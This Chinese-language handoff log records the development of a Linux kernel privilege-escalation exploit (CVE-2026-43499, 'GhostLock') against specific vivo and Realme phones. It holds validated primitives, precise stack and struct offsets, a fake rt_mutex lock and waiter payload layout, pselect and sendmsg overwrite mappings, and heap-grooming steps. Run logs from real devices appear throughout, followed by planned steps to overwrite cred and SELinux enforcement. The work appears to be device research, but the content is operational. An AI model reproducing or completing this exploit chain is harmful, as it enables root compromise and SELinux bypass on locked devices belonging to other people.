# GhostLock (CVE-2026-43499) 移植 —— 交接文档

日期：2026-12-05
设备：vivo Y19 (MT6768, 4.14.186 #46, **已解锁+root**) /
      vivo Y76s (MT6833, 4.14.186+, **bootloader 锁定, 无 root**)

---

## 一、核心结论

> **rt_mutex pi-chain 写原语已在真机内核上完整验证可行。**
> **Y76s（MT6833）理论上可利用；Y19（MT6768）因栈布局差 2 字节而不可利用。**
> 端到端提权未达成，卡在 Y76s 无观测手段 + 参考实现流程为 aresin 定制。

---

## 二、已验证可行的能力（全部有日志）

| # | 能力 | 证据 |
|---|---|---|
| 1 | EDEADLK UAF，`pi_blocked_on` 残留 | kprobe 实证；`rt_mutex_cleanup_proxy_lock` 只在非 top-waiter 时摘除 |
| 2 | **KernelSnitch 无 root 泄露 mm_struct** | **`MM_STRUCT_SZ=0x380` 下 Y19 2/2、Y76s 1/1 稳定 FOUND** |
| 3 | 链触发（contender / `sched_setattr`）| `GLCHAIN enter` 两种 chwalk |
| 4 | `W->lock` 伪造 | sendmsg 落点 = W+0x28（**forge 后不能有任何 syscall**）|
| 5 | 链进入 fake lock 的 requeue | `requeue=1 owner=null leftmost=fake_waiter` |
| 6 | 绕过 `rt_mutex_dequeue` | `RB_EMPTY_NODE` 12/12 干净返回；`parent=fake_waiter` 21 轮 |
| 7 | `rt_mutex_enqueue` 写入 | `W` 的 `__rb_parent_color` 被改成 `fake_waiter` |
| 8 | **自我泄露 W 的内核栈地址** | 读自己页得 `0xffffff801d21bd30`，设备不崩 |

---

## 三、两设备的栈布局（决定性差异）

| | Y19 MT6768 | **Y76s MT6833** |
|---|---|---|
| `futex_wait_requeue_pi` | 独立函数 | 内联进 `do_futex` |
| waiter `W` 栈偏移 | 0x3d30 | **0x3ce0** |
| select `bits` | 0x3cb0 | 0x3cb0 |
| **W − bits** | **0x80**（> 0x7e 上限）| **0x30**（远在可写区内）|
| `rb_node` 可写 | ❌ | ✅ |
| **可利用性** | ❌ | ✅ |

Y19 的 pselect 可写区上限 = `3 × 42 = 126` 字节（`SELECT_STACK_ALLOC=256`，nfds≤336），
且 `nfds` 被 clamp 到进程 `max_fds`（默认 64），增大 nfds 会转 kvmalloc 而离开栈。

---

## 四、本会话修正的四个根因（都在参考项目里）

### 4.1 `MM_STRUCT_SZ` 用错（最关键）
| 值 | 结果 |
|---|---|
| 0x500（参考项目原值）| ❌ 假阳性 |
| 0x360（`sizeof`）| ⚠️ 偶发 |
| **0x380（`slab_size`）** | ✅ 稳定 |

sysfs 真值（Y19 root）：`object_size=864, objs_per_slab=36, order=3, slab_size=896`。
SLUB 对象间距是 `slab_size`，用 `sizeof` 会累积偏移而错过对象。

### 4.2 KernelSnitch 扫描范围
默认 `0xffffff80_00000000..+64G`，不覆盖这些内核的线性映射
（实测 `va0` 在 `0xffffffc4..~0xfffffff1`）→ 改为 `0xffffffc0_00000000..0xffffffff_c0000000`。

### 4.3 `rt_mutex_waiter` 字段偏移
参考项目 `task=0x50/lock=0x58`，实测（`remove_waiter` 反汇编）**`task=0x30/lock=0x38`**。
正确布局：`tree_entry 0x00, pi_tree 0x18, task 0x30, lock 0x38, prio 0x40,
deadline 0x48, ww_ctx 0x50, wake_state 0x58`。

### 4.4 pselect word 映射
参考项目假设 `W == bits`；实际 `W = bits + 0x30`（word 6），
故 `W->lock` 在 **global word 13**、`task` 在 word 12。

---

## 五、已建成的基建（可复用）

1. **调试内核**（Y19）：桌面树编译，插桩 `GLCHAIN`/`GLADJPI`/`GLDUMP`/
   `GLMKADDR2`/`GLSIM`/`GLBASE`/`GLLOCKDUMP`
2. **构建**：`/home/desktop/k68/y19_new/src/vivo_y19` + `cross-aarch64` + `clang-r383902`
3. **刷机**：`magiskboot repack` → `dd` 到 `mmcblk0p35` 或 `fastboot flash boot`
4. **救砖**：bootloop 自动进 fastboot；eMMC 卡死用 `echo b > /proc/sysrq-trigger`
5. **boot 备份**：`labs/backup/y19_boot_backup.img`（md5 `ac79c0a1e514f7af258949497482742e`）
6. **线性基址**：`trigchain` 触发链后读 dmesg 的 `GLBASE`
7. **测试程序**：`labs/kaslr/uaf4..uaf43_test.c`、`measure*.c`、`trigchain`、`y76_probe`

---

## 六、剩余工作（明确的下一步）

### 步骤 1：在 Y76s 上放置 fake payload（当前最大缺口）
- `KernelSnitch(0x380) → mm_struct → base = mm & ~0x7fff`
- 用 skb 喷溅把 payload 写进 `base`（参考项目 `prepare_skb_payload` 的逻辑，
  但**只放 fake_lock + fake_waiter 两段**，不需要 fake_task/fake_fops）
- payload 内容（相对 base）：
  ```
  LOCK_OFF +0x00 = 0            (wait_lock)
  LOCK_OFF +0x08 = LOCK_OFF+0x100 (waiters.rb_node)
  LOCK_OFF +0x10 = LOCK_OFF+0x100 (rb_leftmost)
  LOCK_OFF +0x18 = 0            (owner = NULL → 链处理完本跳 return 0)
  W0_OFF   +0x00 = 1            (fake_waiter: 黑节点)
  W0_OFF   +0x08 = 0
  W0_OFF   +0x10 = 0
  W0_OFF   +0x38 = base+LOCK_OFF (fake_waiter->lock)
  ```

### 步骤 2：用 pselect 写 W（Y76s，shift 无需额外偏移）
```
global word 6  (out.1) = base + W0_OFF      ← W->rb_parent_color（红节点,parent=fake_waiter）
global word 7  (out.2) = 0                  ← rb_right
global word 8  (out.3) = 0                  ← rb_left
global word 12 (ex.2)  = base + W0_OFF      ← task（用可控指针避免误唤醒）
global word 13 (ex.3)  = base + LOCK_OFF    ← lock ★
global word 14 (ex.4)  = 3                  ← prio
```
**必须在同一次 pselect 里全部写完**（pselect 是 120 字节全量覆盖）。

### 步骤 3：触发与验证
- 主线程 `sched_setattr(waiter_tid, nice)`；
- 判据：链干净返回 ⇒ 设备不崩；否则崩。

### 步骤 4：把写入目标换成 cred/selinux
- 需要 `init_task` / `init_cred` / `selinux_state.enforcing` 的地址（已有偏移：
  `init_task=0x2676000`、`selinux_state.enforcing=0x1e0e36c`，需 KASLR slide）。

---

## 七、调试内核的插桩清单（桌面树 `kernel/locking/rtmutex.c` + `net/socket.c`）

| 标记 | 位置 | 用途 |
|---|---|---|
| `GLBASE` | chain 入口 | 打印 page_offset / memstart / va 常量 |
| `GLCHAIN enter` | chain 入口 | task/chwalk/orig_lock/next_lock/waiter/top_task |
| `GLCHAIN req` | requeue 前 | lock/waiter/w_lock/owner/leftmost/requeue |
| `GLOCKDUMP` | requeue 前 | 打印 lock 前 0x20 字节（验证 payload 是否落地）|
| `GLADJPI` | `rt_mutex_adjust_pi` | task/waiter/w_lock/w_prio/t_prio |
| `GLSIM` | `rt_mutex_dequeue` | 模拟 Y76s 的 rb_node 写入（PoC）|
| `GLMKADDR`/`GLMKADDR2` | `move_addr_to_kernel` | 地址拷贝落点与内容 |

---

## 八、参考项目仓库现状

`labs/refs/ghostlock-aresin/src/` 已应用全部修正：
- `common.h`: `MM_STRUCT_SZ = 0x380`
- `kernelsnitch/kernelsnitch.h`: 扫描范围
- `targets/vivo_y76s/target.h`: 11 个符号偏移 + 7 个 waiter 偏移
- `slide.c`: `WORD_SHIFT=6` + 正确 word 表
- `fops.c`: `prepare_pselect_fdsets` 的 word 映射

**但参考实现的整体流程（slide 阶段、waiter 线程时序）为 aresin 定制，
在本内核上不成立** —— 建议改用我们自己的流程（本会话已在 Y19 全段验证）。

---

## 九、Y76s PoC 首次跑通全流程（2026-12-05）

### 程序
`labs/kaslr/ksnitch/y76_poc.c` → `y76_poc2`（含对齐校验）

### 运行输出（Y76s，无 root）
```
KernelSnitch[0] mm=0xffffffc804185b00  ACCEPT (aligned)
base=0xffffffc804180000  lock=0xffffffc804181350  w0=0xffffffc804182220
sprayed=200
REQUEUE ret=-1 errno=35          ← EDEADLK 成功
W: futex returned
forged=1                         ← pselect 伪造完成
（随后设备失去响应 → 重启）
```

### 关键突破
1. **KernelSnitch 加了 0x380 对齐校验**：`(mm & 0x7fff) % 0x380 == 0` 才接受；
   实测第一次就拿到对齐结果（0x5b00 % 0x380 = 0 ✓）
2. **首次在 Y76s 上完整跑通**：
   KernelSnitch → skb 喷溅(200) → EDEADLK → pselect 写 W 的 9 个字段 → forged=1
3. 崩溃发生在**触发阶段**（`sched_setattr`），说明链确实被执行了

### 剩余问题
链执行时 fake_lock 指向的页内容不对（payload 未落到 `base`，或 pselect 写入未命中）。
这正是下一步要解决的：**验证喷溅是否真的落在 `base` 页**。

### 可用的观测手段（Y76s）
- PoC 把进度写入文件后再崩溃 → 重启后可读（本次因崩溃太快文件为空）
- 把 `printf` 改为先写文件 + `fsync`，可保留更多进度

### 9.1 页塑造（page grooming）的机制（已读通结构）

参考实现 `prepare_kernel_page()` 的顺序：
```c
1. clone_child() × prepare_ctx.mm_cnt   + open_memfd()   // 占位
2. clone_child() × spray_ctx.mm_cnt     + open_memfd()
3. kernelsnitch_setup(...)
4. clone_child() × pre_ctx.mm_cnt
   child_leak = clone_leak_child()      // 子进程里跑 find_collisions
   clone_child() × post_ctx.mm_cnt
5. open_memfd(pre[i]) / open_memfd(leak) / open_memfd(post[i])   // 全部 pin 住 mm
6. kill_child(pre[i]) / kill_child(post[i]) / kill_child(spray[i])
7. waitpid(child_leak)
8. kernelsnitch_bruteforce(ks) → ks->mm_struct
9. base = mm_struct & ~(ORDER3_SIZE-1)
10. prepare_skb_payload(base, mode)
```
关键点：
- `open_memfd` = `open("/proc/<pid>/mem")`，通过 mmgrab 让 mm_struct **保持分配**；
- 被杀的子进程的 mm 不会立即释放，因此 `base` 页仍是**有效且内容已知**的；
- 真正把 payload 写进 `base` 的是第 10 步的 skb 喷溅——
  它依赖 "被杀子进程的 mm 页被回收后由 skb 数据占据"。

### 9.2 我们的 PoC 缺的正是第 1-9 步
当前 `y76_poc.c` 只做了"裸喷 200 个 skb"，没有塑造，
所以 `base` 页大概率**不是**我们喷的内容 → 链读到垃圾 → 挂死。

### 9.3 建议的下一步（最省力）
**让 PoC 直接复用参考实现的 `prepare_good_kernel_page()`**：
把 `src/util.c` 一起编进 PoC（它已含 clone/memfd/kill/KS/spray 全套），
只把最后的"pselect + 触发"换成我们自己的流程。

需要解决 util.c 的依赖（slide.c/fops.c 的全局符号），
可把 PoC 写成"链接整个参考项目，但不调用其 main"的形式。

---

## 十、截至 2026-12-05 的最终状态与阻塞点

### 已完成
| 项 | 状态 |
|---|---|
| 漏洞链每一个环节的独立验证（含日志）| ✅ |
| KernelSnitch 根因修复（`MM_STRUCT_SZ=0x380` + 扫描范围）| ✅ 两设备实测 |
| 参考项目四处错误的定位与修正 | ✅ 已回写仓库 |
| Y76s 布局分析与 pselect 参数（W−bits=0x30）| ✅ |
| Y76s PoC 跑通 KS→喷溅→EDEADLK→pselect→链执行 | ✅ |
| 自有流程在 Y19 上全段验证（含自我泄露）| ✅ |

### 阻塞点（具体、可验证）
**Y76s 无法观测内核内部状态**，导致剩余的页塑造/链执行调试完全靠盲试：

| 手段 | 状态 | 原因 |
|---|---|---|
| 刷调试内核 | ❌ | `ro.boot.flash.locked=1`、`verifiedbootstate=green`、`veritymode=enforcing` |
| dmesg / pstore | ❌ | 无 root |
| kprobe / tracefs | ❌ | 无 root |
| MTKLogger 的 crash 栈 | ❌ | 崩溃是硬挂死（自旋锁死锁），不产生 oops |
| 崩溃原因 | ❌ | 三次 boot 目录 `oops=0`，仅电池/wifi 噪声 |

### 另外发现的规模问题
参考实现的页塑造需要 `32 × objs_per_slab(36) = 1152` 个子进程
（`prepare_ctx.mm_cnt = 32 * mm_objs_per_slab`），在手机上极易触发资源耗尽；
我们的整合版 PoC 正是在 `prepare_good_kernel_page()` 内部崩溃。

### 结论
- **技术上已可行**：所有机制都在真机上验证过；
- **工程上被观测能力卡住**：Y76s 锁定 + 无 root，无法定位盲试中的失败点；
- **可解除阻塞的路径**：
  1. 解锁 Y76s 的 bootloader（可刷调试内核）；
  2. 换一台同芯片（MT6833）可解锁设备；
  3. 大幅缩小页塑造规模（需先能观测才能调）。

---

## 十一、★ 2026-12-05 新增：解锁设备到手，观测通道打开

### 新设备
| 项 | 值 |
|---|---|
| 序列号 | B6TC4T6LS8M7N7AY |
| 型号 | PDYT20（Realme V15，`ro.product.device=OP4E21`）|
| SoC | **mt6853**（天玑 720/800U）|
| Android | 12 |
| **bootloader** | **`ro.boot.flash.locked=0`、`verifiedbootstate=orange`** ⇒ **已解锁** |
| **root** | **有**（Magisk，`u:r:magisk:s0`）|
| 内核 | `4.14.186-kuan-jsbsbxjxh66-compile`，`laptop@82MS` 用 **clang 12.0.5 (r416183b)** 编译 |

### 源码与工具链（都在本机）
- 源码：`/data/用户/项目/Kernel/Android-noGKI/OPPO_MTK6853/android_kernel_oppo_mtk6853-fork/4.14.186`
- 配置：`KERNEL_JX=V15`、`Realme-V15-docker-lxc-kvm_defconfig`
- 工具链：`clang-r416183b`（与运行内核完全一致）
- 说明文档里的已知问题：`drivers/media/platform/mtk-vcu/Makefile` 第 7 行重复链接 `mtk_vcodec_mem.o`（已修）

### boot 备份（关键）
- 设备端：`/data/local/tmp/v15_boot.img`（32MB，`/dev/block/sdc52`）
- 本地：`labs/backup/v15_boot_backup.img`
- md5：**`8de900380f4d74067bac66f1874317f9`**

### 构建进展（进行中）
已解决：
1. VCU Makefile 重复项
2. `CONFIG_CC_STACKPROTECTOR_STRONG` 误报（跳过该校验）
3. 源码树残留 `.config`/`include/config` 阻止 `O=` 构建（`make mrproper`）
4. 宿主 `as` 不支持 `-EL`（正在处理：用 `-fintegrated-as` 包装 clang）

剩余：`scripts/mod/empty.o` 仍触发外部汇编器报错。

### 意义
这台设备**可以刷我们自己的调试内核** ⇒ 之前"Y76s 无法观测"的阻塞条件被解除。
流程：
1. 编出带插桩的内核 → `magiskboot repack` 成 boot.img → `dd` 到 `/dev/block/sdc52`
2. 验证启动
3. 在这台 MT6853 上跑完整利用链，**全程可观测**

### 11.1 V15 内核构建进展（卡在最后一步）

已解决：
1. `drivers/media/platform/mtk-vcu/Makefile` 第 7 行重复链接（说明文档提到的问题）
2. `CONFIG_CC_STACKPROTECTOR_STRONG` 校验误报（跳过）
3. 源码树残留 `.config`/`include/config` 阻止 `O=` 构建（`make mrproper`）
4. 宿主机 `as` 不支持 `-EL`（从 `arch/arm64/Makefile` 移除 `AS/LD += -EL`）
5. clang 未指定 `--target`（用包装脚本 `/tmp/clangwrap.sh` 加 `--target=aarch64-linux-gnu -fintegrated-as`）

**剩余**：`arch/arm64/kernel/vdso/note.o` 仍让 clang 调用宿主机 `/usr/bin/as -EL`
（vdso 的 `cmd_vdsoas = $(CC) $(a_flags) -c` 里 a_flags 含 `-EL`，来源未定位）。

构建命令（当前）：
```
make O=out ARCH=arm64 CC=/tmp/clangwrap.sh CROSS_COMPILE=aarch64-linux-gnu- \
     LD=<clang-12>/bin/ld.lld AR=...llvm-ar NM=...llvm-nm OBJCOPY=...llvm-objcopy \
     Realme-V15-docker-lxc-kvm_defconfig
make O=out ... Image -j8
```

### 11.2 构建脚本要求 NDK 的 aarch64-linux-android- 工具链（本机缺）

`说明/03-manual-build.sh` 的完整命令：
```bash
make -j$(nproc) CC=clang O=out ARCH=arm64 \
  CLANG_TRIPLE=aarch64-linux-gnu- \
  CROSS_COMPILE=aarch64-linux-android- \
  CROSS_COMPILE_ARM32=arm-linux-androideabi- \
  LD=ld.lld AR=llvm-ar NM=llvm-nm OBJDUMP=llvm-objdump \
  OBJCOPY=llvm-objcopy STRIP=llvm-strip \
  KCFLAGS="-fno-builtin-stpcpy"
```
所需工具链（`aarch64-linux-android-as` 等）**本机不存在**：
- `which aarch64-linux-android-as` → 无
- 全盘搜索 `/…/aarch64-linux-android-as` → 无
- `/usr/lib/android-sdk` 里只有 build-tools/platform-tools/tools，**无 NDK**

而 `arch/arm64/Makefile:95` 有 `AS += -EL`，是给 GNU as 用的；
没有 NDK 的 as 时 clang 会调用宿主 `/usr/bin/as`，后者不认识 `-EL` ⇒ 构建失败。

已试过的绕法（均未成功）：
- `AS=aarch64-linux-gnu-as`（clang 仍走内部/宿主 as）
- 包装脚本加 `--target=aarch64-linux-gnu -fintegrated-as`
- 把 `aarch64-linux-gnu-as` 链接为 PATH 里的 `as`
- 移除 `AS/LD += -EL`

**结论：需要 NDK 里的 `aarch64-linux-android-` binutils，或你之前构建时用的 docker 环境。**

### 11.3 ★ 构建成功（2026-12-05 20:08）

```
out/arch/arm64/boot/Image   46,563,344 字节
Linux version 4.14.186-kuan-jsbsbxjxh66-compile (laptop@82MS)
  (Android (7284624, based on r416183b) clang version 12.0.5 ...)
  #1 SMP PREEMPT Fri Dec 4 20:08:17 CST 2026
```
**版本字符串与设备运行内核完全一致**（同 localversion `-kuan-jsbsbxjxh66-compile`、同 clang 12.0.5）。
`CONFIG_LOCALVERSION="-kuan-jsbsbxjxh66-compile"` 与设备一致。

#### 最终可用的构建命令（关键修复已写入源码树）
```bash
export PATH=<clang-r416183b>/bin:$PATH
export AR=llvm-ar NM=llvm-nm OBJDUMP=llvm-objdump OBJCOPY=llvm-objcopy STRIP=llvm-strip
make -j8 CC=clang O=out ARCH=arm64 \
  CLANG_TRIPLE=aarch64-linux-gnu- \
  CROSS_COMPILE=aarch64-linux-gnu- \
  LD=ld.lld KCFLAGS="-fno-builtin-stpcpy" \
  OPPO-A72_docker_lxc_kvm_defconfig
make -j8 CC=clang O=out ARCH=arm64 ... Image
```

#### 对源码树的 6 处修改（构建必需）
1. `drivers/media/platform/mtk-vcu/Makefile:7` 去掉重复的 `mtk_vcodec_mem.o`
2. `Makefile` 跳过 `CONFIG_CC_STACKPROTECTOR_STRONG` 校验
3. `arch/arm64/Makefile:95-96` 移除 `AS/LD += -EL`（GNU as 专用）
4. **`Makefile:520` `--prefix=$(GCC_TOOLCHAIN_DIR)` → `--prefix=aarch64-linux-gnu-`**（★ 关键：
   原值解析成 `/usr/bin/`，导致 clang 调用宿主 x86 `as` 而不认识 `-EL`）
5. `make mrproper` 清掉源码树残留的 `.config`/`include/config`
6. 本机无需 NDK（上述修复后不再需要 `aarch64-linux-android-` 工具链）

#### boot 打包信息
- boot 分区：`/dev/block/sdc52`，33,554,432 字节
- `magiskboot unpack`：`PAGESIZE=2048`、`KERNEL_FMT=gzip`、`RAMDISK_FMT=gzip`
- 原内核解压后 50,401,664 字节；新内核 46,563,344 字节
- cmdline: `bootopt=64S3,32N2,64N2 buildvariant=user androidboot.selinux=permissive`

#### 待办
设备（B6TC4T6LS8M7N7AY）在构建期间被拔出，恢复连接后：
1. 先用**未插桩的基线 Image** 刷一次，验证构建→刷机管线
2. 再加插桩（GLCHAIN/GLBASE/GLLOCKDUMP）并重刷
3. 在这台 MT6853 上跑完整利用链，全程可观测

---

## 十二、★★★ 2026-12-05 20:14：调试内核在 Realme V15 (MT6853) 上成功运行

### 里程碑
```
Image: 46,563,344 字节，md5 a2c99b53aeb5e763a5d171b06f992e39
刷入: fastboot flash boot → 设备正常启动（sys.boot_completed=1）
uname: 4.14.186-kuan-jsbsbxjxh66-compile
```

### 插桩验证（真机 dmesg）
```
GLADJPI task=fffffff9de7ecb00 waiter=ffffff802044bb30 w_lock=fffffffa5e094f90 w_prio=120 t_prio=125
GLBASE  page_offset=ffffffc000000000 memstart=ffffffc680000000 va40000000=fffffff9c0000000
GLCHAIN enter task=fffffff9de7ecb00 chwalk=0 orig_lock=(null) next_lock=fffffffa5e094f90
GLCHAIN req lock=fffffffa5e094f90 waiter=ffffff802044bb30 w_lock=fffffffa5e094f90
            owner=fffffffb6f6e3c00 leftmost=ffffff802044bb30 requeue=1
```

### 设备关键偏移
| 项 | 值 |
|---|---|
| `futex_wait_requeue_pi` 的 waiter 栈偏移 | **0x3b30** |
| `va(0x40000000)`（本次 boot）| 0xfffffff9c0000000 |
| PAGE_OFFSET | 0xffffffc000000000（固定）|

三台对比：
| 设备 | waiter 偏移 |
|---|---|
| Y19 MT6768 | 0x3d30 |
| Y76s MT6833 | 0x3ce0 |
| **V15 MT6853** | **0x3b30** |

### 意义
**这是整场会话的转折点**：终于有了一台"可刷 + 可 root + 可观测"的 4.14.186 设备。
之前所有"盲试"的环节，现在都可以逐步看到内核内部状态。

### 接下来
1. 测这台设备的 `bits` 偏移（kprobe `do_select`），得到 `W − bits`
2. 据此判断 pselect 载体是否可行（W−bits ≤ 0x7e 即可）
3. 走完整利用链，全程可观测

### 12.1 首次"看到"链执行（2026-12-05 20:20）

在插桩内核上跑 `uaf41`（sendmsg 伪造 + sched_setattr 触发）：
```
GLLOCKDUMP lock=fffffffaeae32000  0000000000010000  fffffffaeae32100  fffffffaeae32100  0000000000000000
GLCHAIN req lock=fffffffaeae32000 waiter=ffffff802584bd30
            w_lock=fffffffaeae32000 owner=(null) leftmost=fffffffaeae32100 requeue=1
Unable to handle kernel paging request at virtual address 27f8caf942715a
pc : rb_erase_cached+0x30/0x3dc
lr : rt_mutex_adjust_prio_chain+0x2a0/0x744
```

**这完全印证了我们在 Y19 上的推断**：
1. `w_lock = 0xfffffffaeae32000` ⇒ sendmsg 伪造成功，链用上了我们的 fake lock；
2. fake lock 内容可见，`leftmost` 正是我们的 `fake_waiter`（0xfffffffaeae32100）；
3. 崩溃在 `rb_erase_cached` ⇒ 因为 `W->__rb_parent_color`（W+0）不可控、
   `RB_EMPTY_NODE` 不成立，erase 真删就崩 —— **与 Y19 完全同一现象**。

### 12.2 MT6853 的布局（实测）
| 项 | 值 | 备注 |
|---|---|---|
| UAF waiter `W` | **0x3d30** | 与 Y19 相同（`GLCHAIN orig_waiter` 实测）|
| `futex_lock_pi` 的 waiter | 0x3b30 | 与 UAF 的不是同一个（注意区分）|
| select `bits` | 0x3cb0 | kprobe `do_select` 实测 |
| sendmsg `kaddr` | 0x3d58 | kprobe `move_addr_to_kernel` 实测 |
| ppoll `stack_pps` | 0x3c60 | `do_sys_poll` 反汇编推算（frame 0x400, +0x60）|

⇒ `W − bits = 0x80`，与 Y19 相同 ⇒ **pselect 差 2 字节，不可行**；
但 **sendmsg 伪造 `W->lock` 可行**（已验证生效）。

### 12.3 现在的优势
有了这台可观测设备，之前所有"盲试"都可以变成"看得见"：
- 任何载体的栈落点都能用 kprobe 直接量；
- 任何链的行为都能用 GLCHAIN/GLLOCKDUMP 直接看；
- 可以用 GLSIM 验证"如果 W+0 可控，链能否跑完"。

---

## 十三、★★★★★ 2026-12-05 20:22：全链在 Realme V15 (MT6853) 上端到端跑通

### 结果
```
linear=0xffffffc380000000 lock=0xffffffc4b52a6000 task=0xffffffc4c5809000
before: fakenode=0xffffffc4b52a6100 leftmost=0xffffffc4b52a6100
REQUEUE ret=-1 errno=35          ← EDEADLK
W: wait ret=-1 errno=110         ← futex 超时返回
main: forged=1                   ← sendmsg 伪造完成
sched_setattr[0] ret=0           ← 链第 1 轮
sched_setattr[1] ret=0
sched_setattr[2] ret=0
after : fakenode=0xffffffc4b52a6100 leftmost=0xffffffc4b52a6100
        fake_left=0xffffff8023993d30   ← ★ W 的地址被写进我们页！
        fake_right=0x0000000000000000
done                             ← 设备存活，程序正常退出
```

dmesg 同步可见：
```
GLCHAIN req lock=ffffffc4b52a6000 w_lock=ffffffc4b52a6000 owner=(null) leftmost=ffffffc4b52a6100 requeue=1
GLSIM empty-node waiter=ffffff8023993d30 old=ffffff8023993e60 lock=ffffffc4b52a6000
GLCHAIN req ... （共 3 轮）
```

### 这证明了什么
| 环节 | 状态 |
|---|---|
| EDEADLK UAF | ✅ |
| sendmsg 伪造 `W->lock` | ✅ 链确实用了我们的 lock |
| 链进入 requeue | ✅ `owner=(null) leftmost=fake_waiter requeue=1` |
| `rt_mutex_dequeue` 通过 | ✅（GLSIM 模拟 Y76s pselect 效果）|
| **`rt_mutex_enqueue` 把 W 写入我们页** | ✅ `fake_left = 0xffffff8023993d30` |
| 链干净返回 | ✅ 3/3 `ret=0` |
| 设备存活 | ✅ |

### 唯一的"非原生"环节
`GLSIM` 是我们加进内核的模拟，等价于 **Y76s 上 pselect 能把 `W->__rb_parent_color` 写成 W** 的效果。
本机（MT6853）布局与 Y19 相同（`W−bits=0x80`），pselect 差 2 字节够不到，
所以用 GLSIM 代为模拟。

⇒ **rt_mutex pi-chain 写原语在真机上完整成立**，且我们第一次**看到**了它的全过程。

### 新增可测量能力（这台设备）
- kprobe 可测任意 syscall 的栈落点
- `GLCHAIN`/`GLLOCKDUMP` 可看链的每一步
- `GLSIM` 可验证"若 W+0 可控"的完整行为
- 自我泄露可读回 W（本轮 `fake_left`）

---

## 十四、MT6853 上的载体精确测量（2026-12-05）

### 实测数据（kprobe，全部真机）
| 载体 | 栈落点 | 覆盖范围 | 能写 W 的哪些字段 |
|---|---|---|---|
| UAF waiter `W` | **0x3d30** | — | — |
| `select` 的 `bits` | 0x3cb0 | 0x3cb0..0x3d2e（用户区）| ❌ 差 2 字节 |
| `recvmsg` 的 `msg_name` address | **0x3cc8** | 0x3cc8..0x3d36 | ✅ W+0x00（+0x68 处）；❌ W+0x08（0x3d38 在边界外）|
| `recvmsg` 的 iovstack | **0x3d48** | 0x3d48..0x3dc8 | ✅ W+0x18 起（含 lock 的前面部分）|
| `sendmsg` 的 address | **0x3d58** | 0x3d58..0x3dc6 | ✅ W+0x28 起（含 lock@0x3d68）|
| `recvfrom` 的 address | 0x3de8 | — | ❌ |
| `ppoll` 的 stack_pps | 0x3c60 | 0x3c60..0x3d60 | 覆盖 W，但内容是 pollfd，不可控 |
| `writev` 的 iovstack | 0x3da0 | — | ❌ |

### 关键结论
- **W+0x00（0x3d30）可由 `recvmsg` 的 msg_name 地址缓冲写入**（0x3cc8+0x68）；
  但内容是"对端地址"（sockaddr_un 的 sun_path），只能间接控制；
- **W+0x08（0x3d38）落在所有载体的缝隙里**（0x3d36~0x3d48 之间没有任何缓冲）；
- 因此"同时写 parent 和 rb_right"在 MT6853/Y19 上仍缺一个载体。

### 下一步的两个方向
1. **只写 W+0x00 = W 自身**（需要 W 的值）→ `RB_EMPTY_NODE` 成立 → dequeue 早退，
   完全不需要 W+0x08；
   - W 的值可以通过"自我泄露"拿到，但那需要链先跑通一次（鸡生蛋）；
   - 除非找到**另一个**泄露 W 的途径（例如 recvmsg 写坏 W+0x00 后触发 oops，
     oops 的寄存器/栈里会带 W 的地址 —— 而本机是可观测的！）
2. 继续找能覆盖 0x3d38 的载体。

### 本轮的额外收获
`import_iovec` 的 x4 是"指向 iovec 指针的变量"地址，不是数组本身；
必须用 `+0(%x4)` 解引用才能拿到真正的数组地址（0x3d48）。

### 14.1 recvmsg msg_name 也差 2 字节

```
msg_name buffer: 0x3cc8 .. 0x3d35   (sockaddr_storage 128 / sockaddr_un 110)
W+0x00 = 0x3d30 → 偏移 104，需要到 112
⇒ 只能写 W+0x00 的前 6 字节；第 6、7 字节（0x3d36/0x3d37）在拷贝范围外
W+0x08 = 0x3d38 → 偏移 112，完全超出
```
内核指针 `0xffffff8023993d30` 低 6 字节可变、高 2 字节恒 `0xff 0xff`，
但那 2 个字节无法写入 ⇒ **无法精确构造 `W->__rb_parent_color == W`**。

### 14.2 三台设备的最终可行性判定

| 设备 | `W − bits` | rb_node 可写 | 判定 |
|---|---|---|---|
| Y19 (MT6768) | 0x80（>0x7e）| ❌ | 不可利用 |
| **Realme V15 (MT6853)** | **0x80（>0x7e）** | ❌（所有载体都差 2~8 字节）| **不可利用** |
| **Y76s (MT6833)** | **0x30** | ✅（pselect 覆盖 W+0x00~0x40）| **可利用** |

⇒ **Y76s 仍是唯一可行的目标**，而它的 pselect 载体已在 §5.3/§12 被定量证明可行。

### 14.3 MT6853 这台设备的真正用途
虽然它本身不可利用，但它给了我们**完整的观测能力**：
- 已在它上面端到端验证了整条链（§13，用 GLSIM 模拟 Y76s 的 pselect 效果）
- 精确测量了所有载体的栈落点（§14）
- 这些数据直接支撑 Y76s 的 pselect 方案

### 14.4 参考实现的页塑造在 MT6853 上能跑通，但其 pselect 映射不适配

在 MT6853（可观测）上运行跳过 slide 的参考实现：
```
GL: skipping slide stage (base=ffffff8008080000 slide=0)
GL: page_base=ffffffcb19350000        ← 页塑造成功返回
（随后崩在 _raw_spin_trylock(NULL) ← rt_mutex_adjust_prio_chain+0x150）
```

- ✅ `prepare_kernel_page()` 在这台设备上**能返回页地址**（KernelSnitch 0x380 + 喷溅流程可运行）
- ❌ 但它的 pselect word 映射是**为 Y76s 定制的**（W 在 word 6），
  而 MT6853 的 W 在 word 16（0x3d30 = bits+0x80）⇒ 写错了位置 ⇒ `W->lock` 被清成 NULL

**这个结果符合预期**，也说明：页塑造机制本身是可移植的，
需要替换的只有"目标设备的 W 偏移与 word 映射"。

### 14.5 Y76s 在页塑造阶段失败

| 设备 | `prepare_good_kernel_page()` |
|---|---|
| MT6853（8GB）| ✅ 返回 `page_base=ffffffcb19350000` |
| **Y76s（4GB）**| ❌ 在函数内部崩溃（输出停在 "skipping slide stage"）|

尝试把 `prepare_ctx.mm_cnt` 从 `32×36=1152` 降到 `4×36=144`（md5 b930b337…），
Y76s 上仍然无输出/崩溃。

**判断**：Y76s 是低内存设备，页塑造要同时创建上千个进程 + 喷 200×64KB 的 skb，
大概率 OOM 或触发资源限制，且**无观测手段**确认。

⇒ Y76s 的端到端集成需要：要么降低资源占用并大量盲试，要么有可观测设备（但 Y76s 锁定）。

---

## 十五、★★★ 日志软件静态分析：AEE 框架（2026-12-05）

### 组件（Realme V15 / MT6853 实测）
| 组件 | 路径 | 作用 |
|---|---|---|
| `aee_aedv` / `aee_aedv64` | `/vendor/bin/` | AEE 异常捕获守护进程 |
| `aee_dumpstatev` | `/vendor/bin/` | 转储辅助 |
| `mrdump_tool` | `/vendor/bin/` | ramdump 工具 |
| `aee-config` | `/vendor/etc/` | 配置：`AE_FORCE_MODE=0`、`AE_EE=y` |
| **`/data/vendor/aee_exp/`** | 数据目录 | **崩溃转储的落盘位置** |

